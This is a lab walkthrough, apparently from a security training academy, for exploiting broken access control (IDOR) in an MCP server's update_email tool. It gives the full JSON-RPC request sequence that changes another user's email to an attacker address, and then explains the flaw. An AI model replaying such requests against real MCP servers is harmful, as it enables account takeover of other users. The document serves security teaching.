# Lab 02 – Broken access control in an MCP server tool

**Difficulty:** Apprentice  
**Category:** MCP Server Vulnerabilities  
**Goal:** Change `carlos`'s email address by exploiting an MCP tool that trusts a client-supplied `username` argument.

---

## Background

The shop exposes an MCP server at `/mcp`. Users authenticate with an API key (shown on `/my-account`) sent in an `Authorization: Bearer` header. The `update_email` tool accepts an optional `username` argument — the server uses it directly to decide which account to update, rather than deriving the target from the authenticated session.

---

## Attack Flow

### Step 1 – Get your API key

Log in as `wiener:peter` and copy the API key from `/my-account`.

### Step 2 – Initialize the MCP session

```
POST /mcp
Authorization: Bearer <api_key>
Content-Type: application/json
Accept: application/json, text/event-stream

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

### Step 3 – List tools and spot the IDOR

```json
{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}
```

The `update_email` tool schema:
```json
{
  "name": "update_email",
  "inputSchema": {
    "properties": {
      "username": { "type": "string", "description": "The account to update. Defaults to your account." },
      "email":    { "type": "string", "description": "The new email address" }
    },
    "required": ["email"]
  }
}
```

`username` is optional and **not validated against the authenticated session** — classic IDOR.

### Step 4 – Exploit: update carlos's email

```json
{
  "jsonrpc": "2.0",
  "id": 3,
  "method": "tools/call",
  "params": {
    "name": "update_email",
    "arguments": {
      "username": "carlos",
      "email": "attacker@evil.com"
    }
  }
}
```

Response: `"Email updated for carlos"` — lab solved.

---

## Why This Works

The server uses the authenticated API key to identify the caller, but the `update_email` tool uses the `username` argument to decide the **target**. There is no check that the caller owns the targeted account. This is a horizontal privilege escalation / IDOR: any authenticated user can modify any other user's email.

**Hint from the lab:** *"Read each tool's input schema carefully, including any arguments that a normal client wouldn't need to send."* — the hidden `username` parameter is the giveaway.
